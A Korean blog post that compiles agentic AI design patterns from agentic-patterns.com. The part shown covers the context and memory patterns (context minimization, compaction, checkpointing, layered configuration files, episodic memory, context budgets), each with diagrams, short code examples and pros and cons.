---
layout: post
title: "Agentic Patterns 모음 (212개)"
date: 2026-12-04
tags: ["AI Agent", "Agentic Patterns", "LLM", "Reference"]
description: "agentic-patterns.com의 패턴 212개를 카테고리 8개로 묶어 한 글에 정리했어요. ASCII 그림, Mermaid, 예제 코드, 문제와 해결, 장단점을 담았어요."
---

{% raw %}
원본: [Agentic Patterns Snippets](https://esc5221.github.io/awesome-agentic-patterns/) (출처: [agentic-patterns.com](https://agentic-patterns.com/)) · 카테고리 8개 · 패턴 212개 (2026-12-04에 [agentic-patterns.com](http://agentic-patterns.com/) 원본과 비교해 105개 추가)

## 목차

1. Context & Memory (컨텍스트 & 메모리) · 24개
2. Feedback Loops (피드백 루프) · 17개
3. Learning & Adaptation (학습 & 적응) · 7개
4. Orchestration & Control (오케스트레이션 & 제어) · 61개
5. Reliability & Eval (신뢰성 & 평가) · 32개
6. Security & Safety (보안 & 안전) · 25개
7. Tool Use & Environment (도구 사용 & 환경) · 29개
8. UX & Collaboration (UX & 협업) · 17개

---

# Context & Memory (컨텍스트 & 메모리)

패턴 24개

---

## Context-Minimization Pattern

`context-minimization-pattern` · [View Original →](https://agentic-patterns.com/patterns/context-minimization-pattern/)

### Flow (ASCII)

```text
User Input ──▶ [Transform] ──▶ Safe Output
    │              │
    │         ┌────┴────┐
    └────────▶│ REMOVE  │
              │ tainted │
              └─────────┘

Context:  [████ tainted ████] → [██ clean ██]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[User Input] --> B[Transform]
          B --> C[Remove Input]
          C --> D[Execute]
          D --> E[Summarize]
```

### Example

```python
sql = LLM("to SQL", user_prompt)
remove(user_prompt)  # tainted tokens gone
rows = db.query(sql)
answer = LLM("summarize", rows)  # clean context
```

### Problem

사용자 입력이 컨텍스트에 남아 이후 생성에 영향을 주고, 악의적 명령을 주입할 수 있음

### Solution

안전한 중간 형태로 변환 후 신뢰할 수 없는 부분 삭제. 이후 추론은 신뢰된 데이터만 사용

### When to use

- 고객 서비스 챗봇
- 의료 Q&A 시스템
- 초기 입력이 후속 단계에 영향 주면 안 되는 멀티턴 플로우

### Trade-offs: Pros

- 단순함, 추가 모델 불필요
- 프롬프트 인젝션 방지

### Trade-offs: Cons

- 대화 뉘앙스 손실
- 너무 공격적이면 UX 저하

---

## Context Window Anxiety Management

`context-window-anxiety-management` · [View Original →](https://agentic-patterns.com/patterns/context-window-anxiety-management/)

### Flow (ASCII)

```text
Context Window: [████████████░░░░░░░░] 60%

Without Management:          With Management:
├─ "Running low..."         ├─ "Plenty of space"
├─ Summarize early          ├─ Continue working
└─ Rush completion          └─ Thorough output

Buffer: Enable 1M ──▶ Cap at 200k ──▶ Psychological runway
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Enable 1M tokens] --> B[Cap usage at 200k]
          B --> C[Add reassurance prompts]
          C --> D[Model works thoroughly]
```

### Example

```python
prompt = """
CONTEXT GUIDANCE: You have 200k+ tokens.
Do NOT rush or summarize prematurely.
""" + user_input + """
Remember: Context is NOT a constraint.
"""
```

### Problem

모델이 윈도우 한계 근처에서 '컨텍스트 불안'을 보이며 성급하게 요약하거나 작업을 서둘러 완료함.

### Solution

충분한 버퍼 여유를 제공하고 컨텍스트가 풍부하다고 명시적으로 안심시켜 불안 행동을 방지.

### When to use

- 긴 코딩 또는 리서치 세션
- 지속적인 집중이 필요한 작업
- 모델이 '공간 부족' 언급 시

### Trade-offs: Pros

- 조기 작업 포기 방지
- 더 철저한 작업 가능
- 모델 특유의 행동 극복

### Trade-offs: Cons

- 모델별 튜닝 필요
- 토큰 사용량 증가 가능
- 공격적 프롬프팅 오버헤드

---

## Dynamic Context Injection

`dynamic-context-injection` · [View Original →](https://agentic-patterns.com/patterns/dynamic-context-injection/)

### Flow (ASCII)

```text
User ──▶ "@Button.tsx" ──▶ [Read File] ──▶ Inject
                                              │
User ──▶ "/user:deploy" ──▶ [Load Cmd] ──────┤
                                              ▼
                         Agent [Enriched Context] ──▶ Continue
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant U as User
          participant A as Agent
          participant FS as File System
          participant C as Commands
          U->>A: @src/Button.tsx
          A->>FS: Read file
          FS-->>A: Content
          U->>A: /user:deployment
          A->>C: Load command
          C-->>A: Instructions
          A-->>U: Continue with context
```

### Example

```bash
# File injection via @mention
@src/components/Button.tsx

# Slash command injection
/user:deployment
# Loads ~/.claude/commands/deployment.md

# Both inject into agent context
```

### Problem

에이전트는 종종 온디맨드로 특정 컨텍스트가 필요하지만 정적 파일 편집이나 텍스트 붙여넣기는 비효율적이다.

### Solution

파일에는 @멘션, 재사용 프롬프트에는 /슬래시 명령어를 사용해 세션 중 동적으로 컨텍스트 주입.

### When to use

- 작업 중 특정 파일 내용 필요
- 복잡한 지시사항 자주 재사용
- 유연한 컨텍스트 관리 원할 때

### Trade-offs: Pros

- 타겟팅된 컨텍스트 주입
- 재사용 가능한 슬래시 명령어
- 효율적인 레이지 로딩

### Trade-offs: Cons

- 특수 구문 학습 필요
- 과도한 컨텍스트 주입 가능
- 명령어 설정 오버헤드

---

## Filesystem-Based Agent State

`filesystem-based-agent-state` · [View Original →](https://agentic-patterns.com/patterns/filesystem-based-agent-state/)

### Flow (ASCII)

```text
workspace/
├── state/
│   ├── step1_results.json  ◄── Checkpoint
│   ├── step2_results.json  ◄── Checkpoint
│   └── progress.txt
└── logs/
    └── execution.log

Step1 ──▶ [Save] ──▶ Step2 ──▶ [Save] ──▶ Step3
              │                    │
              ▼                    ▼
         [Interrupt]          [Resume]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Start] --> B{Checkpoint Exists?}
          B -->|Yes| C[Load State]
          B -->|No| D[Execute Step]
          C --> D
          D --> E[Save Checkpoint]
          E --> F{More Steps?}
          F -->|Yes| D
          F -->|No| G[Done]
```

### Example

```python
if os.path.exists("state/step1.json"):
    data = json.load(open("state/step1.json"))
else:
    data = perform_step1()
    json.dump(data, open("state/step1.json", "w"))
# Resume from checkpoint if interrupted
```

### Problem

장기 실행 에이전트 워크플로우가 중단되면 컨텍스트 윈도우의 상태가 세션 간에 유지되지 않아 모든 진행이 소실됨

### Solution

중간 결과를 파일에 저장하여 워크플로우 재개 및 실패 복구가 가능한 내구성 있는 체크포인트 생성

### When to use

- 비용이 큰 작업이 있는 다단계 워크플로우
- 세션 한계를 초과하는 장기 실행 작업
- 실패 복구가 필요한 워크플로우

### Trade-offs: Pros

- 중단 후 워크플로우 재개 가능
- 데이터 손실 방지
- 중간 결과 검사 가능

### Trade-offs: Cons

- 체크포인트/복구 로직 필요
- 파일 I/O로 인한 오버헤드
- 오래된 상태로 인한 혼란 가능

---

## Layered Configuration Context

`layered-configuration-context` · [View Original →](https://agentic-patterns.com/patterns/layered-configuration-context/)

### Flow (ASCII)

```text
Enterprise ──┐
  ~/.claude ─┼──▶ Merge ──▶ Agent Context
   project/ ─┤
    .local ──┘

Priority: local > project > user > enterprise
```

### Flow (Mermaid)

```mermaid
flowchart LR
          E[Enterprise] --> M[Merge]
          U[User Global] --> M
          P[Project] --> M
          L[Local] --> M
          M --> C[Context Window]
```

### Example

```bash
# Auto-discovered hierarchy
/enterprise/CLAUDE.md    # Org policies
~/.claude/CLAUDE.md      # User prefs
./CLAUDE.md              # Project rules
./CLAUDE.local.md        # Personal overrides
```

### Problem

매번 프롬프트에 컨텍스트를 수동으로 제공하는 것은 번거롭고, 글로벌 컨텍스트는 너무 넓거나 좁음

### Solution

파일 시스템 계층에 따라 레이어드 설정 파일(enterprise, user, project, local)을 자동 탐색 및 병합

### When to use

- 멀티 프로젝트 환경
- 팀 전체 정책
- 개인 커스터마이징

### Trade-offs: Pros

- 수동 컨텍스트 불필요
- 범위별 커스터마이징

### Trade-offs: Cons

- 병합 충돌 가능
- 탐색 복잡도

---

## Curated Code Context Window

`curated-code-context-window` · [View Original →](https://agentic-patterns.com/patterns/curated-code-context-window/)

### Flow (ASCII)

```text
MainAgent: "Find UserModel definitions"
     │
     ▼
SearchSubagent ──▶ [Index] ──▶ Top 3 snippets
     │
     ▼
Context: [user_service.py] [models/user.py] [auth.py]
     │
     ▼
MainAgent: edit_file(UserService) ✓
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          MainAgent->>SearchSubagent: Find UserModel
          SearchSubagent-->>MainAgent: 3 file snippets
          MainAgent->>Context: Inject snippets
          MainAgent->>Tool: edit_file()
```

### Example

```python
search = SearchSubagent(index="code_index")
snippets = search.find("UserModel", top_k=3)

context.inject(snippets)  # Only 3 files
agent.edit("UserService")  # Focused work
```

### Problem

전체 저장소를 컨텍스트에 덤프하면 모델이 노이즈에 압도되고 추론이 느려짐.

### Solution

검색 서브에이전트를 사용하여 상위 K개의 관련 코드 스니펫만 메인 에이전트 컨텍스트에 주입.

### When to use

- 대규모 코드베이스 작업 시
- 특정 모듈에 집중된 추론 필요 시
- 토큰 효율성이 중요할 때

### Trade-offs: Pros

- 노이즈 감소로 명확성 향상
- 토큰 사용량 대폭 감소
- 컨텍스트 불안 완화

### Trade-offs: Cons

- 인덱스를 최신 상태로 유지해야 함
- 검색 서브에이전트 복잡성 추가
- 엣지 케이스 의존성 놓칠 수 있음

---

## Episodic Memory Retrieval

`episodic-memory-retrieval-injection` · [View Original →](https://agentic-patterns.com/patterns/episodic-memory-retrieval-injection/)

### Flow (ASCII)

```text
Episode Done ──▶ Write Memory Blob ──▶ [Vector DB]
                                           │
New Task ──▶ Embed Prompt ──▶ Query ───────┘
                               │
                               ▼
                         top-k Memories
                               │
                               ▼
               Agent [Context + Hints] ──▶ Execute
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant A as Agent
          participant V as Vector DB
          A->>V: Store memory (event, outcome)
          Note over A: New task arrives
          A->>V: Query similar memories
          V-->>A: top-k results
          A->>A: Inject as context hints
          A->>A: Execute with memory
```

### Example

```python
# After episode completion
memory_db.write({
    "event": "refactored auth module",
    "outcome": "broke session handling",
    "rationale": "missed dependency"
})

# On new task
hints = memory_db.retrieve(task, top_k=3)
agent.execute(task, context_hints=hints)
```

### Problem

상태 비저장 호출은 에이전트가 이전 결정을 잊게 만들어 반복과 얕은 추론을 야기한다.

### Solution

벡터 기반 에피소드 메모리 추가: 이벤트/결과/근거 블롭 저장, 유사한 top-k 메모리 검색, 힌트로 주입.

### When to use

- 장기 실행 에이전트 세션
- 작업 간 연속성 필요
- 반복 실수 방지

### Trade-offs: Pros

- 풍부한 연속성
- 반복 실수 감소
- 과거로부터 학습

### Trade-offs: Cons

- 미정리 시 검색 노이즈
- 저장 비용
- 오래된 메모리 문제

---

## Memory Synthesis from Execution Logs

`memory-synthesis-from-execution-logs` · [View Original →](https://agentic-patterns.com/patterns/memory-synthesis-from-execution-logs/)

### Flow (ASCII)

```text
Task Diaries              Synthesis
────────────              ─────────
[Diary 1] ──┐
[Diary 2] ──┼──▶ Synthesis Agent ──▶ Patterns
[Diary 3] ──┘              ↓
                    CLAUDE.md / Commands
```

### Flow (Mermaid)

```mermaid
flowchart LR
          D1[Diary 1] --> S[Synthesis]
          D2[Diary 2] --> S
          D3[Diary 3] --> S
          S --> P[Patterns]
          P --> M[CLAUDE.md]
```

### Example

```python
# Synthesis prompt
synthesis_agent("""
Review 50 task diaries.
Find patterns appearing 3+ times.
Output: rules, commands, tests
""")
```

### Problem

작업 로그에 가치있는 학습 내용이 있지만 너무 구체적이어서 어떤 패턴이 일반화되는지 알기 어려움

### Solution

구조화된 작업 다이어리를 작성하고 주기적으로 로그를 종합하여 재사용 가능한 패턴 추출

### When to use

- 반복되는 작업 유형
- 실패로부터 학습
- 조직 메모리 구축

### Trade-offs: Pros

- 패턴 발견
- 증거 기반 규칙

### Trade-offs: Cons

- 저장 공간 오버헤드
- 거짓 패턴 위험

---

## Proactive Agent State Externalization

`proactive-agent-state-externalization` · [View Original →](https://agentic-patterns.com/patterns/proactive-agent-state-externalization/)

### Flow (ASCII)

```text
Agent ──▶ [Work] ──▶ Write Notes ──▶ [state.md]
                          │
                          ▼
               ┌─────────────────────┐
               │  Template Schema    │
               │  • Objective        │
               │  • Progress         │
               │  • Knowledge Gaps   │
               └─────────────────────┘
                          │
                          ▼
                Validate ──▶ External Memory
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Agent Work] --> B[Write Notes]
          B --> C[Template Validation]
          C --> D{Complete?}
          D -->|Yes| E[Merge to Memory]
          D -->|No| F[Prompt Clarification]
          F --> B
```

### Example

```python
class StateManager:
    def capture_state(self, agent_notes):
        structured = self.parse_notes(agent_notes)
        missing = self.validate(structured)
        if missing:
            return self.prompt_clarification(missing)
        return self.merge_with_memory(structured)
```

### Problem

모델이 상태 보존을 위해 자발적으로 노트를 작성하지만, 자체 생성된 요약은 불완전하고 실제 작업보다 토큰을 소비할 수 있음.

### Solution

에이전트 자기 문서화를 위한 구조화된 템플릿과 검증을 제공하고, 외부 메모리 시스템을 폴백으로 결합.

### When to use

- 장시간 개발 세션
- 다중 세션 연구 작업
- 상태 공유가 필요한 서브에이전트 조율

### Trade-offs: Pros

- 모델의 자연스러운 행동 활용
- 세션 연속성 확보
- 감사 추적 생성

### Trade-offs: Cons

- 진행보다 문서화에 토큰 소비 가능
- 불완전한 자기 평가 위험
- 검증 오버헤드 필요

---

## Curated File Context Window

`curated-file-context-window` · [View Original →](https://agentic-patterns.com/patterns/curated-file-context-window/)

### Flow (ASCII)

```text
Task: "Add validation to signup()"
           │
           ▼
  ┌─────────────────────────────────────┐
  │ PRIMARY: UserController.java (full) │
  ├─────────────────────────────────────┤
  │ CONTEXT SNIPPETS:                   │
  │  - UserService.validateUser()       │
  │  - SignupDTO: fields + annotations  │
  └─────────────────────────────────────┘
           │
           ▼
      Agent: Focused edit ✓
```

### Flow (Mermaid)

```mermaid
flowchart TB
          A[Parse task] --> B[Identify primary files]
          B --> C[Search subagent: rg/index]
          C --> D[Extract snippets]
          D --> E[Assemble context]
          E --> F[Agent executes]
```

### Example

```python
primary = load_full("UserController.java")
secondary = search.find("signup", top_n=5)
snippets = [extract_methods(f) for f in secondary]

context = f"""
### PRIMARY: {primary}
### SNIPPETS: {snippets}
"""
```

### Problem

모든 파일을 프롬프트에 로드하면 토큰 한계 초과 및 관련 없는 코드의 노이즈 발생.

### Solution

주요 파일과 검색 서브에이전트의 순위 결과에서 요약된 보조 파일만 로드.

### When to use

- 멀티파일 리팩토링 작업
- 대규모 저장소에서 기능 구현
- 환각을 최소화해야 할 때

### Trade-offs: Pros

- 최소 프롬프트 크기, 목표 집중
- 빠른 응답, 적은 환각
- 대규모 저장소로 확장 가능

### Trade-offs: Cons

- 파일 검색 서비스 필요
- 순위가 부정확하면 중요 파일 누락 가능
- 인덱스 최신 상태 유지 필요

---

## Agent-Powered Codebase Q&A / Onboarding

`agent-powered-codebase-qa-onboarding` · [View Original →](https://agentic-patterns.com/patterns/agent-powered-codebase-qa-onboarding/)

### Flow (ASCII)

```text
Developer                  Agent                  Codebase
    │                        │                        │
    │  "Where is DB config?" │                        │
    ├───────────────────────▶│                        │
    │                        │   Search/Index/Analyze │
    │                        ├───────────────────────▶│
    │                        │◀───────────────────────┤
    │  "config/database.js"  │                        │
    │◀───────────────────────┤                        │
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          Developer->>Agent: "Where is the database connection configured?"
          Agent->>Codebase: Search/Analyze
          Agent-->>Developer: "It's configured in config/database.js"
```

### Example

```python
# Natural language codebase Q&A
agent.ask("How does user auth work?")
# Agent searches, analyzes, responds:
# "Auth is in auth/service.py, uses JWT,
#  called by UserController.login()"
```

### Problem

대규모 코드베이스 이해와 온보딩이 어렵고, 수동으로 코드 경로를 추적하는 데 시간이 많이 소요됨

### Solution

검색/인덱싱/Q&A 능력을 갖춘 AI 에이전트가 자연어 질문에 답하며 코드 구조를 설명

### When to use

- 새 프로젝트에 온보딩할 때
- 복잡한 시스템 디버깅 시
- 코드 간 상호작용 파악이 필요할 때
- 특정 모듈/파일의 목적을 빠르게 이해해야 할 때

### Trade-offs: Pros

- 온보딩 시간 대폭 단축
- 자연어로 코드베이스 탐색 가능
- 컨텍스트 기반 정확한 답변

### Trade-offs: Cons

- 인덱싱 품질에 답변 품질 의존
- 대규모 코드베이스 인덱싱 비용

---

---

## Anchored Structured Context Compaction

`anchored-structured-context-compaction` · [View Original →](https://agentic-patterns.com/patterns/anchored-structured-context-compaction/)

> 타입이 있는 상태 블록(고정된 목표와 제약, 검증된 결정, artifact registry, 미해결 blocker)을 유지하고, compaction마다 새로 밀려난 구간만 이 블록에 병합함. 그래서 긴 세션에서도 정확한 세부 정보가 표류하지 않고 남음.

### Diagrams & Code

```mermaid
flowchart LR
    U["User messages"] -->|"verbatim copy by the harness"| P["Pinned goal and constraints"]
    R["Tool results"] -->|"identifiers read by the harness"| G["Artifact registry"]
    A["Anchored state block"] --> S["Merge the evicted span into the block"]
    N["Evicted messages since the last boundary"] --> S
    S --> D["Updated decisions, steps, and blockers"]
    P --> C["Next context"]
    G --> C
    D --> C
    T["Recent turns kept verbatim"] --> C
```

```javascript
def compact(history, anchored):
    cut = split_at_turn_boundary(history)   # keep each tool call with its result
    evicted, tail = history[:cut], history[cut:]

    merged = summarize(
        previous=anchored.mergeable,        # sections 2 and 4
        new_messages=evicted,               # only the span that leaves the context
        rules="Preserve existing facts. Add new progress and decisions. "
              "Keep failed approaches with the reason. Use exact paths and ids.")
    anchored.decisions = merged.decisions
    anchored.steps = merged.steps
    anchored.artifacts |= ids_from_tool_results(evicted)   # code, not the model

    if tokens(anchored) > anchored.budget:
        archive_to_files(anchored.stale_items)             # keep only a pointer

    anchored.goal = user_goal_verbatim(history)            # copied, never rewritten
    return [anchored, *tail]                               # pinned block, then raw tail
```

### Problem

긴 세션은 context window를 넘으므로 agent가 오래된 턴을 요약하고 그 요약으로 계속 진행해야 함. Context Window Auto-Compaction은 언제 compaction하고 overflow 뒤에 어떻게 재시도하는지만 다루고, 무엇이 남는지는 정하지 않음. 자유 형식 요약은 경계마다 다른 세부를 잃고, 여러 번 반복되면 telephone-game 효과처럼 손실이 쌓임. 그 결과 정확한 경로가 '그 config 파일'이 되고, 초기 규칙이 사라지고, 실패한 접근을 반복하고, 정한 결정을 다시 논쟁함.

### Solution

자유 형식 요약을 모든 compaction에서 유지되는 anchored state block으로 바꿈. 블록에는 4개 섹션이 있음: harness가 원문 그대로 복사하는 Immutable Goal & Hard Constraints, 근거와 실패 이유를 담은 Verified Facts & Decisions, tool 결과에서 harness가 추출하는 Artifact Registry, Completed Steps & Open Blockers 체크리스트. 각 compaction 경계에서 summarizer는 밀려난 메시지와 현재 블록만 받아 항목을 추가하고 갱신하며, 새 요약을 처음부터 쓰지 않음. 최근 턴과 tool 결과는 원문 그대로 남기고, tool call과 그 결과를 절대 분리하지 않음. 블록이 예산을 넘으면 오래된 세부를 파일로 보관하고 pointer만 남김.

### When to use

- 세션이 길어서 compaction이 여러 번 일어남
- 작업이 정확한 식별자(파일 경로, record id, schema version, URL)에 의존함
- compaction 뒤에 이전 제약이나 실패한 접근이 다시 나타남
- 작업에 바뀌면 안 되는 고정 목표와 엄격한 제약이 있음

### Avoid when

- 세션이 compaction 없이 context window에 들어감
- 정확한 식별자가 중요하지 않은 대화형 세션
- server-side compaction이 이미 작업이 믿을 수 있는 상태를 돌려줌

### Trade-offs: Pros

- 목표, 제약, 정확한 식별자가 compaction 횟수와 상관없이 남음
- 실패한 접근과 정한 결정이 계속 보여서 agent가 반복하거나 다시 열지 않음
- reviewer가 agent가 볼 상태를 블록에서 직접 읽을 수 있음
- 각 병합은 새 구간만 처리함

### Trade-offs: Cons

- 블록이 매 턴 token을 쓰고, 작업에 맞지 않는 schema는 유용한 세부를 버림
- 보존만 하는 병합은 정리하지 않으면 오래된 사실이 쌓임
- harness가 목표 고정, 식별자 추출, 요약 검증 등 일을 더 함
- 정돈된 블록이 잃은 것이 없다는 잘못된 확신을 줄 수 있음

### How to use it

1. **스키마를 정의해요.** 각 섹션에 이름, 목적, 필수 형식을 정해요. 섹션이 빠진 요약은 거부하고, 한 번 고치라고 요청해요.
2. **바뀌면 안 되는 것을 고정해요.** 사용자의 목표와 제약을 사용자 메시지에서 코드로 그대로(verbatim) 복사해요. 이 내용은 모델이 다시 쓰는 블록 밖에 둬요.
3. **도구 결과에서 식별자를 모아요.** artifact registry는 요약 모델의 기억이 아니라 도구 출력으로 채워요. registry의 각 경로를 실제로 있는 파일과 비교해요.
4. **병합하고, 그다음 검증해요.** 밀려난 구간과 현재 블록을 보내요. 병합 후, 필수 섹션이 모두 있는지 확인해요. 각 식별자가 아직 원본과 맞는지도 확인해요.
5. **실패를 드러내요.** 고친 뒤에도 요약이 유효하지 않으면, 원본 기록을 더 많이 남겨요. 그리고 세션을 degraded로 표시해요.
6. **블록의 예산을 정해요.** tail을 위한 공간이 남도록 토큰 예산을 정해요. 예산을 넘는 세부 내용은 파일로 보관하고, 포인터를 남겨요([Filesystem-Based Agent State](https://filesystem-based-agent-state.md/) 참고).
7. **이웃 패턴과 함께 써요.** 언제 압축할지는 런타임이 정하게 해요. 세션 안의 진행 상황은 [Working Memory via Task Tracking](https://working-memory-via-todos.md/)으로 작업 목록에 남겨요. 블록은 경계에서만 바뀌어요. 그래서 경계 사이에서는 프롬프트 접두사가 그대로 유지돼요([Prompt Caching via Exact Prefix Preservation](https://prompt-caching-via-exact-prefix-preservation.md/) 참고).

### Evidence

- **근거 등급:** `medium` (엔지니어링 글과 오픈소스 구현 1개가 근거예요. 4개 섹션 스키마는 이 항목이 종합한 것이에요)
- **가장 중요한 발견:**
  - Anthropic은 Claude Code의 압축(compaction)을 모델 패스 하나로 설명해요. 이 패스는 "architectural decisions, unresolved bugs, and implementation details"를 보존하고, 그다음 "the five most recently accessed files"로 이어서 작업해요. Anthropic은 복잡한 에이전트 트레이스로 압축 프롬프트를 조정하고, 먼저 재현율(recall)을 최대화하라고 권해요.
  - OpenAI는 Codex의 압축을 설명해요. 토큰이 임계값을 넘으면, 입력은 "a new, smaller list of items that is representative of the conversation"이 돼요. Responses API는 암호화된 압축 항목을 주는 `/responses/compact` 엔드포인트를 추가해요.
  - OpenClaw는 정확한 형식의 구조화된 요약을 요청해요(Goal, Constraints & Preferences, Done / In Progress / Blocked가 있는 Progress, Key Decisions, Next Steps, Critical Context). 그리고 "Preserve exact file paths, function names, and error messages"라고 지시해요. 이전 요약이 있으면, 새 메시지를 보존, 추가, 갱신 규칙과 함께 보내요.
  - OpenClaw는 분할 지점에서 도구 호출과 그 결과를 짝으로 유지해요. 읽고 수정한 파일을 압축 항목에 저장하고, 요약 길이에 상한을 둬요. 감사(audit)에 실패하면 요약에 `qualityDegraded` 표시를 해요.
- **검증되지 않음 / 불분명:** 반복 압축에서 생기는 표류(drift)를 측정한 출처는 없어요. 타입이 있는 요약과 자유 형식 요약을 비교한 출처도 없어요. Anthropic과 OpenAI는 점진적 병합을 설명하지 않아요. 4개 섹션과 하네스에 고정된 목표는 이 항목이 종합한 것이에요.

### References

- [Effective context engineering for AI agents](https://www.anthropic.com/engineering/effective-context-engineering-for-ai-agents) (Anthropic Engineering, September 2025): 아키텍처 결정, 해결하지 않은 버그, 구현 세부 내용을 보존하는 compaction.
- [Unrolling the Codex agent loop](https://openai.com/index/unrolling-the-codex-agent-loop/) (OpenAI Engineering): 긴 코딩 에이전트 루프에서 쓰는 실제 운영 환경의 context compaction.
- [OpenClaw](https://github.com/openclaw/openclaw): 실제 운영 에이전트의 transcript compaction과 검증.
- 관련 패턴: [Context Window Auto-Compaction](https://context-window-auto-compaction.md/) (언제 compaction하고 어떻게 다시 시도하는지), [Filesystem-Based Agent State](https://filesystem-based-agent-state.md/) (보관한 세부 내용을 어디에 두는지), [Prompt Caching via Exact Prefix Preservation](https://prompt-caching-via-exact-prefix-preservation.md/) (경계 사이에서 prefix를 캐시 가능하게 유지), [Working Memory via Task Tracking](https://working-memory-via-todos.md/) (세션 안 진행 상황을 위한 작업 목록)

---

## Context Budget as a Governed Resource

`context-budget-as-a-governed-resource` · [View Original →](https://agentic-patterns.com/patterns/context-budget-as-a-governed-resource/)

> 항상 로드되는 context를 source별로 측정하고, 증가 추세에 경고하며, 무인 agent 실행에 엄격한 비용 상한과 fan-out 한도를 둠.

### Diagrams & Code

```javascript
baseline = sum(estimate_tokens(src) for src in always_loaded_sources)
record(baseline, per_source_breakdown)
if baseline > median(history, weeks=4..8) * (1 + margin):
    alert(top_growth_sources())
```

### Problem

항상 로드되는 context는 조용히 쌓임. instruction 파일, memory index, skill 설명, hook 설정이 각각 모든 세션의 모든 턴에 비용을 내는 'ghost tokens'를 더함. 하나하나는 작지만 합계는 매주 몇 퍼센트씩 늘고, 품질은 떨어지고 비용은 오르지만 눈에 띄게 실패하지 않음. 무인 agent는 아무도 보지 않는 사이에 token을 써서 한 job의 사용량 회귀가 몇 주씩 이어질 수 있음.

### Solution

context budget을 다른 관리 자원처럼 측정하고, 추세를 보고, 상한을 둠. 항상 로드되는 모든 source(instruction 파일, memory index, skill과 agent 설명, hook command 문자열)를 source별로 측정하고(chars/4 근사로 충분) 기록을 남김. baseline이 이전 4–8주 중앙값보다 +10–25% 넘으면 경고해서 절대 상한이 못 잡는 누적을 잡음. 모든 scheduled agent 실행에 평소 주기의 10–50x 크기인 비용 상한(--max-budget-usd 같은 flag)을 두고, multi-agent workflow는 실행 전에 agent 수를 추정하고 모든 단계에 상한을 둠. memory와 index 파일에 line/KB 상한과 overflow 규칙을 두고, compaction 때 남겨야 할 것(근거 있는 결정, 진행 중 편집, 열린 질문)을 적은 standing note를 둠.

### When to use

- 파일이 모든 agent 세션에 자동으로 로드됨
- agent가 schedule에 따라 무인으로 실행됨
- multi-agent workflow가 발견한 데이터에 따라 fan-out함

### Avoid when

- 항상 로드되는 context도 무인 실행도 없음
- 상한 크기 설정이 한도를 정할 수 없는 정당한 대형 실행을 중단시킴

### Trade-offs: Pros

- 조용한 비용 증가라는 실패 유형을 잡음
- source별 귀속으로 감이 아니라 대상을 정해 줄일 수 있음
- 상한이 폭주 실패를 한정된 실패로 바꿈

### Trade-offs: Cons

- 관리할 counter가 하나 더 생김
- 추정값이 실제 tokenizer 수와 어긋남
- 상한을 안전벨트가 아니라 조절기로 잡으면 정당한 대형 실행이 중단될 수 있음

### How to use it

어떤 파일이 모든 세션에 자동으로 로드되거나, 어떤 에이전트가 사람 없이 실행되면 바로 이 패턴을 적용해요. 먼저 기준 카운터부터 만들어요(오후 한나절 정도의 작업이에요). 그다음 이미 있는 정기 리뷰에 추세 알람을 붙여요(주간 감사가 자연스러운 자리예요). 그 뒤에 예약 작업에 상한을 추가해요. 소스별 분석은 그 자체로 비용을 회수하는 부분이에요. 총합은 무언가가 커졌다는 것만 알려 줘요. 소스별 분석은 무엇을 줄여야 하는지 알려 줘요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:** 한 프로덕션 워크스페이스가 주간 기준선이 약 20% 오른 것을 잡아냈고, 같은 날 세 가지 증가 원인을 찾아냈어요(원인별 분석 덕분에 알림에 바로 대응할 수 있어요). 한 리서치 워크플로가 한 번 실행에서 100개가 넘는 에이전트로 과하게 팬아웃한 뒤, 예산 상한과 팬아웃 한도를 도입했어요.
- **검증되지 않음 / 불확실:** 임계값(+10–25% 여유, 10–50x 상한 크기)은 한 워크스페이스의 튜닝 값이에요. chars/4는 코드가 많은 텍스트를 적게 셉니다. 그래서 추정값은 절대값이 아닌 상대값으로 보세요.

### References

- [Agent Workspace Architecture — PATTERNS.md #9](https://github.com/jimy-r/agent-workspace-architecture/blob/main/PATTERNS.md#9-context-is-a-budget-not-a-constant) — 이 항목을 가져온 원본 패턴 페이지예요 (META_[ARCHITECTURE.md](http://architecture.md/)의 Token Budget 모듈 상세: ghost-token 기준선 카운터, 실행별 비용 원장, 예산 상한, compaction 지침)
- [Anthropic: Effective context engineering for AI agents](https://www.anthropic.com/engineering/effective-context-engineering-for-ai-agents) — 이 거버넌스 계층이 실제로 적용하는 벤더 가이드예요

---

## Context Window Auto-Compaction

`context-window-auto-compaction` · [View Original →](https://agentic-patterns.com/patterns/context-window-auto-compaction/)

> context overflow 오류를 잡고, 상한이 있는 reserve headroom으로 transcript를 compaction하고 검증한 뒤, 요청을 자동으로 재시도함.

### Diagrams & Code

```typescript
async function compactEmbeddedPiSession(params: {
  sessionFile: string;
  config?: Config;
}): Promise<CompactResult> {
  // 1. Load session and configure reserve tokens
  const sessionManager = SessionManager.open(params.sessionFile);
  const settingsManager = SettingsManager.create(workspaceDir, agentDir);

  // Cap reserve tokens at 25% of the context budget
  const reserveTokens = resolveEffectiveCompactionReserveTokens({
    contextTokenBudget: resolveContextTokenBudget(params.config),
    reserveTokens: settingsManager.getCompactionReserveTokens(),
  });

  // 2. Sanitize session history for model API
  const prior = sanitizeSessionHistory({
    messages: session.messages,
    modelApi: model.api,
    modelId,
    provider,
    sessionManager,
  });

  // 3. Model-specific validation
  const validated = provider === "anthropic"
    ? validateAnthropicTurns(prior)
    : validateGeminiTurns(prior);

  // 4. Compact the session
  const result = await session.compact(customInstructions);

  // 5. Estimate tokens after compaction
  let tokensAfter: number | undefined;
  try {
    tokensAfter = 0;
    for (const message of session.messages) {
      tokensAfter += estimateTokens(message);
    }
    // Sanity check: tokensAfter should be less than tokensBefore
    if (tokensAfter > result.tokensBefore) {
      tokensAfter = undefined;  // Don't trust the estimate
    }
  } catch {
    tokensAfter = undefined;
  }

  return {
    ok: true,
    compacted: true,
    result: {
      summary: result.summary,
      tokensBefore: result.tokensBefore,
      tokensAfter,
    },
  };
}
```

```typescript
// Reserve summary/housekeeping headroom without letting it
// dominate small model windows.
const MAX_COMPACTION_RESERVE_RATIO = 0.25;

